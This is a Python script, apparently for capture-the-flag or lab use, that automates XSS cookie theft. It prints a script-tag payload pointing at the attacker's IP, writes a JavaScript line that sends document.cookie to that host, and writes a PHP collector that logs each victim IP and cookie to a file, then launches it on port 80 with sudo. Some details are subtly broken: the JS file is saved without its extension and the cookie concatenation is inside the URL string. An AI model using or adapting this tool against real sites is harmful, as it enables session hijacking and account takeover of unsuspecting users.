import os
import sys
import subprocess

def help():
    print("""
Usage: python3 xss-cookie-stealer.py <IP>

Options:
  -h, --help    Show this help message and exit

Description:
  This script creates a web-server directory containing an 'index.php' and a 'script.js' for capturing cookies. 
  It then starts a PHP server on port 80 to serve these files.

Steps:
  1. Provide your IP address as a command-line argument. The script will generate and display the XSS payload.
  2. The generated payload will be:
     <script src="http://<IP>/script.js"></script>
  3. The script automatically creates the web-server directory, generates the required files, and starts the PHP server on port 80.
    """)
    
def web_server(ip):
    JS_payload = f'<script src="http://{ip}/script.js"></script>'
    # Image_payload = f'<img src="invalid" onerror="window.location=\'http://{ip}/script.js\'">'
    print(f"JS payload: {JS_payload}")
    # print(f"JS payload: {Image_payload}")
    
    #  Create a Web-server directory
    os.makedirs("web-server", exist_ok=True)

    #  Create the script.js file
    # Image() is a built-in JavaScript constructor that creates a new HTML image element in memory.
    
    script_js_content = f"new Image().src='http://{ip}/index.php?c=+document.cookie;'"
    with open("web-server/script","w") as f:
        f.write(script_js_content)
    
    # Create the index.php file
    index_php_content = """<?php
    if (isset($_GET['c'])) {
        $list = explode(";", $_GET['c']);
        foreach ($list as $key => $value) {
            $cookie = urldecode($value);
            $file = fopen("cookies.txt", "a+");
            fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\\n");
            fclose($file);
        }
    }
?>"""

    with open("web-server/index.php", "w") as index_php_file:
        index_php_file.write(index_php_content)

    # Notify user
    print(f"Files created successfully in the 'web-server' directory.")

    # Start the PHP web server with sudo privileges
    try:
        subprocess.run(["sudo", "php", "-S", "0.0.0.0:80", "-t", "web-server"], check=True)
    except subprocess.CalledProcessError as e:
        print(f"Error starting PHP server: {e}")
        sys.exit(1)
        
        
if __name__ == "__main__":
    if len(sys.argv) == 2 and (sys.argv[1] == "-h" or sys.argv[1] == "--help"):
        help()
        sys.exit(0)
    
    if len(sys.argv) != 2:
        print("[!] Error: IP address is required. Please enter your VPN IP address.")
        help()
        sys.exit(1)

    ip = sys.argv[1]
    web_server(ip)
